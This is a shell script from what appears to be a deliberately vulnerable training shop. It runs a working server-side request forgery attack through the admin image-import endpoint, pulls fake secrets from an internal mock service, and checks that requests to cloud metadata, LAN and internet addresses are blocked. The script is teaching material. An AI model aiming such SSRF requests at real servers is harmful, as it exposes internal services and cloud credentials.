#!/bin/sh
# Scenario 04 - A01 Broken Access Control: SSRF in the admin image import.
#
# The admin "import product image from URL" feature fetches any URL and serves
# the response back. This makes the server read an internal-only service and
# hands the attacker its (fake) secrets, then shows that the container network
# still blocks the host, the LAN, cloud metadata and the internet.
# Targets only this demo shop and its own mock internal service.
#
# Usage: scenarios/04_ssrf.sh [base-url]
#        base-url defaults to http://127.0.0.1:8080
set -eu

BASE="${1:-http://127.0.0.1:8080}"
JAR=$(mktemp)
trap 'rm -f "$JAR"' EXIT

echo "Target: $BASE"
echo "Logging in as admin@lampenladen.example..."
curl -fsS -c "$JAR" -X POST "$BASE/api/login" \
  -H 'Content-Type: application/json' \
  --data '{"email":"admin@lampenladen.example","password":"demo-admin-not-real"}' > /dev/null
echo

echo "1) SSRF to the internal inventory service (http://mock-internal/):"
IMAGE_URL=$(curl -fsS -b "$JAR" -X POST "$BASE/api/admin/products/3/image" \
  -H 'Content-Type: application/json' \
  --data '{"url":"http://mock-internal/internal/metadata"}' \
  | python3 -I -c 'import json,sys; print(json.load(sys.stdin)["image_url"])')
echo "   server stored the response at $IMAGE_URL; fetching it back:"
echo
curl -fsS "$BASE$IMAGE_URL" | sed 's/^/   /'
echo
echo "2) The same feature cannot escape the container network:"
for url in \
  "http://169.254.169.254/latest/meta-data/" \
  "http://1.1.1.1/" \
  "http://10.0.2.2/" ; do
  # No -f here: a blocked target returns HTTP 502 with a JSON error body that
  # we want to read, rather than discard.
  err=$(curl -sS -b "$JAR" -X POST "$BASE/api/admin/products/3/image" \
    -H 'Content-Type: application/json' --data "{\"url\":\"$url\"}" \
    | python3 -I -c 'import json,sys; print(json.load(sys.stdin).get("error","?"))')
  printf '   %-40s -> %s\n' "$url" "$err"
done
echo
echo "Done. See docs/scenarios/04-ssrf.en.md for how this would be fixed."
